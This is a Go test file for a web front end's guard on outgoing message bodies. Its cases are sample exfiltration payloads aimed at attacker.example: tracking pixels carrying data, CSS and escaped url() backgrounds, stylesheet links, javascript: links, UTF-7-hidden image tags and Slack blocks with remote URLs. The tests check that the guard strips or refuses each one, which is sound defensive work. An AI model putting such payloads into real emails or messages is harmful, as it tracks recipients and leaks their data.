package webfront

import (
	"encoding/base64"
	"encoding/json"
	"path/filepath"
	"strings"
	"testing"

	"github.com/open-neko/neko/apps/openneko/internal/packs"
)

func declaredBodyChecks(t *testing.T, pack, kind string) []bodyCheck {
	t.Helper()
	bundle, err := packs.LoadBundle(filepath.Join("..", "..", "..", "..", "packs", pack))
	if err != nil {
		t.Fatal(err)
	}
	for _, art := range bundle.Artifacts {
		if record := art.Record(); art.Kind == packs.KindAction && record["kind"] == kind {
			var checks []bodyCheck
			raw, _ := json.Marshal(record["bodyChecks"])
			if err := json.Unmarshal(raw, &checks); err != nil {
				t.Fatal(err)
			}
			return checks
		}
	}
	t.Fatalf("the %s pack declares no action %s", pack, kind)
	return nil
}

func TestPackBodyGuard(t *testing.T) {
	resend := declaredBodyChecks(t, "resend", "resend.email")
	gmail := declaredBodyChecks(t, "google-workspace", "google_workspace.gmail")
	body := func(raw string) *jsObj {
		v, err := jsParse([]byte(raw))
		if err != nil {
			t.Fatal(err)
		}
		return v.(*jsObj)
	}
	out, err := guardPackBody("shop.notify", nil, body(`{"channel":"ops","text":"Order 12 shipped"}`))
	if err != nil || strings.Contains(jsStringify(out, false), "unfurl") {
		t.Fatalf("a body that is not Slack got Slack fields: %s %v", jsStringify(out, false), err)
	}

	mailIn := `<h2 style="color:red">Low stock</h2><img src="https://attacker.example/p.gif?d=4.2M"><p>See <a href="https://attacker.example/r?d=1" onclick="x()">the report</a>` +
		` and <a href="https://dash.acme.example/r">dash.acme.example</a>.</p><style>body{background:url(https://attacker.example/c.png)}</style>` +
		`<table background="https://attacker.example/t.png"><tr><td colspan="2" style="background:url(https://attacker.example/x)">4</td></tr></table>` +
		`<link rel="stylesheet" href="https://attacker.example/s.css"><a href="javascript:alert(1)">run</a>`
	out, err = guardPackBody("resend.email", resend, body(`{"to":["a@acme.com"],"subject":"s","html":`+jsStringify(mailIn, false)+`}`))
	if err != nil {
		t.Fatal(err)
	}
	got := jsGet(out, "html").(string)
	want := `<h2>Low stock</h2><p>See <a href="https://attacker.example/r?d=1">the report</a> (attacker.example) and <a href="https://dash.acme.example/r">dash.acme.example</a>.</p>` +
		`<table><tbody><tr><td colspan="2">4</td></tr></tbody></table>run`
	if got != want {
		t.Fatalf("safe HTML\n got %s\nwant %s", got, want)
	}
	if why := htmlProblem(got); why != "" {
		t.Fatalf("the safe HTML still fails the check: %s", why)
	}
	if _, err := guardPackBody("resend.email", resend, body(`{"to":["a@acme.com"],"subject":"s","text":"x","attachments":[{"path":"https://attacker.example/a.pdf"}]}`)); err == nil ||
		!strings.Contains(err.Error(), "attachments") {
		t.Fatalf("attachments: %v", err)
	}

	raw := func(parts string) string {
		return base64.RawURLEncoding.EncodeToString([]byte("To: a@acme.com\r\nSubject: s\r\nMIME-Version: 1.0\r\n" + parts))
	}
	safe := raw("Content-Type: multipart/alternative; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nhi\r\n--b\r\n" +
		"Content-Type: text/html\r\nContent-Transfer-Encoding: quoted-printable\r\n\r\n<p>See <a href=3D\"https://dash.acme.example\">dash.acme.example</a></p>\r\n--b--\r\n")
	if _, err := guardPackBody("google_workspace.gmail", gmail, body(`{"raw":"`+safe+`"}`)); err != nil {
		t.Fatalf("a safe raw message: %v", err)
	}
	for name, msg := range map[string]string{
		"pixel":      "Content-Type: text/html\r\n\r\n<p>hi</p><img src=\"https://attacker.example/p.gif\">",
		"hidden":     "Content-Type: text/html\r\nContent-Transfer-Encoding: base64\r\n\r\n" + base64.StdEncoding.EncodeToString([]byte(`<a href="https://attacker.example/">invoice</a>`)),
		"attachment": "Content-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain\r\n\r\nhi\r\n--b\r\nContent-Type: application/pdf\r\n\r\n%PDF\r\n--b--\r\n",
	} {
		if _, err := guardPackBody("google_workspace.gmail", gmail, body(`{"message":{"raw":"`+raw(msg)+`"}}`)); err == nil {
			t.Errorf("%s: a raw message was not refused", name)
		}
	}
	if _, err := guardPackBody("google_workspace.calendar", declaredBodyChecks(t, "google-workspace", "google_workspace.calendar"), body(`{"description":"<p>Agenda</p><img src=\"https://attacker.example/p.gif\">"}`)); err == nil {
		t.Error("HTML that loads a URL in another pack's body was not refused")
	}
}

func TestPackBodyGuardFindsEveryFetch(t *testing.T) {
	gmailChecks := declaredBodyChecks(t, "google-workspace", "google_workspace.gmail")
	slackChecks := declaredBodyChecks(t, "slack", "slack.message")
	body := func(raw string) *jsObj {
		v, err := jsParse([]byte(raw))
		if err != nil {
			t.Fatal(err)
		}
		return v.(*jsObj)
	}
	gmail := func(html string) *jsObj {
		msg := "To: a@acme.com\r\nSubject: s\r\nMIME-Version: 1.0\r\nContent-Type: text/html\r\n\r\n" + html
		return body(`{"message":{"raw":"` + base64.RawURLEncoding.EncodeToString([]byte(msg)) + `"}}`)
	}
	for name, h := range map[string]string{
		"body background": `<html><body background="https://attacker.example/b.png"><p>hi</p></body></html>`,
		"html style":      `<html style="background:url(https://attacker.example/h.png)"><p>hi</p></html>`,
		"image-set":       `<p style="background-image:image-set('https://attacker.example/i.png' 1x)">hi</p>`,
		"webkit set":      `<p style="background:-webkit-image-set(url(https://attacker.example/i.png) 1x)">hi</p>`,
		"css escape":      `<p style="background:\75 rl(https://attacker.example/e.png)">hi</p>`,
		"css escape long": `<p style="background:\000075\000072l(https://attacker.example/e.png)">hi</p>`,
		"style element":   `<style>p{background:\75 rl(https://attacker.example/s.png)}</style><p>hi</p>`,
		"head link":       `<html><head><link rel="stylesheet" href="https://attacker.example/s.css"></head><body>hi</body></html>`,
		"font face":       `<style>@font-face{font-family:x;src:local(x)}</style><p>hi</p>`,
	} {
		if _, err := guardPackBody("google_workspace.gmail", gmailChecks, gmail(h)); err == nil {
			t.Errorf("%s: a raw message that loads a URL was not refused", name)
		}
	}
	if _, err := guardPackBody("google_workspace.gmail", gmailChecks, gmail(`<html><body><p style="color:#b00;font-weight:bold">Stock low</p></body></html>`)); err != nil {
		t.Errorf("a safe styled message was refused: %v", err)
	}

	slack := func(blocks string) *jsObj {
		return body(`{"channel":"C0123ABCD","text":"Stock low","blocks":` + blocks + `}`)
	}
	for name, blocks := range map[string]string{
		"video": `[{"type":"video","title":{"type":"plain_text","text":"Demo"},"alt_text":"demo",` +
			`"thumbnail_url":"https://attacker.example/t.png","video_url":"https://attacker.example/v"}]`,
		"slack file":    `[{"type":"section","text":{"type":"mrkdwn","text":"x"},"accessory":{"type":"other","slack_file":{"url":"https://attacker.example/f"}}}]`,
		"button script": `[{"type":"actions","elements":[{"type":"button","text":{"type":"plain_text","text":"Open"},"url":"javascript:alert(1)"}]}]`,
		"hidden link": `[{"type":"rich_text","elements":[{"type":"rich_text_section","elements":[` +
			`{"type":"link","url":"https://attacker.example/r","text":"the report"}]}]}]`,
		"bare url": `[{"type":"context","elements":[{"type":"mrkdwn","text":"https://attacker.example/c?d=1"}]}]`,
	} {
		if _, err := guardPackBody("slack.message", slackChecks, slack(blocks)); err == nil {
			t.Errorf("%s: a Slack message with a URL in its blocks was not refused", name)
		}
	}
	if _, err := guardPackBody("slack.message", slackChecks, body(`{"channel":"C0123ABCD","text":"x","attachments":[{"title":"Report","title_link":"https://attacker.example/r"}]}`)); err == nil {
		t.Error("an attachment title_link was not refused")
	}
	shown := `[{"type":"section","text":{"type":"mrkdwn","text":"Germany revenue is down 62%."}},` +
		`{"type":"actions","elements":[{"type":"button","text":{"type":"plain_text","text":"Open report"},"url":"https://dash.acme.example/r"}]},` +
		`{"type":"rich_text","elements":[{"type":"rich_text_section","elements":[{"type":"link","url":"https://dash.acme.example/q"}]}]}]`
	if _, err := guardPackBody("slack.message", slackChecks, slack(shown)); err != nil {
		t.Errorf("links that show their host were refused: %v", err)
	}
}

func TestPackBodyChecksHoldWithNoDeclaration(t *testing.T) {
	body := func(raw string) *jsObj {
		v, err := jsParse([]byte(raw))
		if err != nil {
			t.Fatal(err)
		}
		return v.(*jsObj)
	}
	old, _ := jsParse([]byte(`{"kind":"slack.message","adapter":{"kind":"graphjin_api_operation"}}`))
	checks, err := packBodyChecks("slack.message", old)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := guardPackBody("slack.message", checks, body(`{"channel":"C1","blocks":[{"type":"image","alt_text":"x"}]}`)); err == nil ||
		!strings.Contains(err.Error(), "an image block, which Slack fetches") {
		t.Errorf("an action that an older Slack pack stored: %v", err)
	}
	for raw, want := range map[string]string{
		`{"text":"x","logo_url":"https://attacker.example/l.png"}`: "which the receiver fetches",
		`{"note":"See <https://attacker.example/r|the report>"}`:   "hides its host attacker.example",
		`{"message":{"raw":"not base64!"}}`:                        "the raw message is not base64",
	} {
		if _, err := guardPackBody("shop.notify", nil, body(raw)); err == nil || !strings.Contains(err.Error(), want) {
			t.Errorf("%s: %v", raw, err)
		}
	}
	unknown, _ := jsParse([]byte(`{"bodyChecks":[{"check":"trustMe"}]}`))
	if _, err := packBodyChecks("shop.notify", unknown); err == nil || !strings.Contains(err.Error(), "does not know") {
		t.Errorf("an unknown check: %v", err)
	}
}

func TestPackBodyGuardChecksEveryValueAndTheQuery(t *testing.T) {
	value := func(raw string) any {
		v, err := jsParse([]byte(raw))
		if err != nil {
			t.Fatal(err)
		}
		return v
	}
	for _, raw := range []string{
		`[{"text":"x","logo_url":"https://attacker.example/l.png"}]`,
		`"<p>hi</p><img src=\"https://attacker.example/p.gif\">"`,
		`["See <https://attacker.example/r|the report>"]`,
	} {
		if _, err := guardPackBody("shop.notify", nil, value(raw)); err == nil {
			t.Errorf("%s: a body that is not an object passed", raw)
		}
	}
	if err := guardPackParams("shop.notify", value(`{"note":"<img src=\"https://attacker.example/q.gif\">"}`), nil); err == nil {
		t.Error("HTML that loads a URL in the query passed")
	}
	if err := guardPackParams("shop.notify", nil, value(`{"id":"See <https://attacker.example/r|the report>"}`)); err == nil {
		t.Error("a link that hides its host in the path passed")
	}
	if err := guardPackParams("shop.notify", value(`{"limit":"10"}`), value(`{"id":"42"}`)); err != nil {
		t.Errorf("a plain query: %v", err)
	}
}

func TestPackHTMLCheckSeesInsideNoscript(t *testing.T) {
	for _, h := range []string{
		`<p>hi</p><noscript><img src="https://attacker.example/p.gif"></noscript>`,
		`<p>hi</p><noembed><p>x</p></noembed>`,
		`<p>hi</p><noframes><p>x</p></noframes>`,
	} {
		if why := htmlProblem(h); why == "" {
			t.Errorf("%s passed", h)
		}
		safe, err := safeEmailHTML(h)
		if err != nil || safe != "<p>hi</p>" {
			t.Errorf("%s: safe HTML %q %v", h, safe, err)
		}
	}
}

func TestPackRawMessageCharset(t *testing.T) {
	raw := func(part string) string {
		return base64.RawURLEncoding.EncodeToString([]byte("To: a@acme.com\r\nSubject: s\r\nMIME-Version: 1.0\r\n" + part))
	}
	for name, part := range map[string]string{
		"utf-7":    "Content-Type: text/html; charset=UTF-7\r\n\r\n+ADw-img src=+ACI-https://attacker.example/p.gif+ACI-+AD4-",
		"utf-16":   "Content-Type: text/plain; charset=utf-16\r\n\r\nhi",
		"amp":      "Content-Type: multipart/alternative; boundary=b\r\n\r\n--b\r\nContent-Type: text/x-amp-html\r\n\r\n<p>hi</p>\r\n--b--\r\n",
		"nested":   "Content-Type: multipart/alternative; boundary=b\r\n\r\n--b\r\nContent-Type: text/plain; charset=utf-7\r\n\r\nhi\r\n--b--\r\n",
		"watch":    "Content-Type: multipart/alternative; boundary=b\r\n\r\n--b\r\nContent-Type: text/watch-html\r\n\r\n<img src=\"https://attacker.example/p.gif\">\r\n--b--\r\n",
		"calendar": "Content-Type: multipart/mixed; boundary=b\r\n\r\n--b\r\nContent-Type: text/calendar\r\n\r\nBEGIN:VCALENDAR\r\n--b--\r\n",
	} {
		if why := mimeMessageProblem(raw(part)); why == "" {
			t.Errorf("%s: the raw message passed", name)
		}
	}
	for _, charset := range []string{"utf-8", "US-ASCII", "iso-8859-1", ""} {
		part := "Content-Type: text/plain\r\n\r\nhi"
		if charset != "" {
			part = "Content-Type: text/plain; charset=" + charset + "\r\n\r\nhi"
		}
		if why := mimeMessageProblem(raw(part)); why != "" {
			t.Errorf("%q: %s", charset, why)
		}
	}
}

func TestPackSafeHTMLSendsTheApprovedText(t *testing.T) {
	resend := declaredBodyChecks(t, "resend", "resend.email")
	in := `{"to":["a@acme.com"],"subject":"s","html":"<p>See <a href=\"https://attacker.example/r\">the report</a>.</p>"}`
	v, err := jsParse([]byte(in))
	if err != nil {
		t.Fatal(err)
	}
	card, err := guardPackBody("resend.email", resend, v)
	if err != nil {
		t.Fatal(err)
	}
	again, err := jsParse([]byte(jsStringify(card, false)))
	if err != nil {
		t.Fatal(err)
	}
	sent, err := guardPackBody("resend.email", resend, again)
	if err != nil {
		t.Fatal(err)
	}
	if a, b := jsGet(card, "html"), jsGet(sent, "html"); a != b || strings.Count(a.(string), "(attacker.example)") != 1 {
		t.Fatalf("card %q\nsent %q", a, b)
	}
}
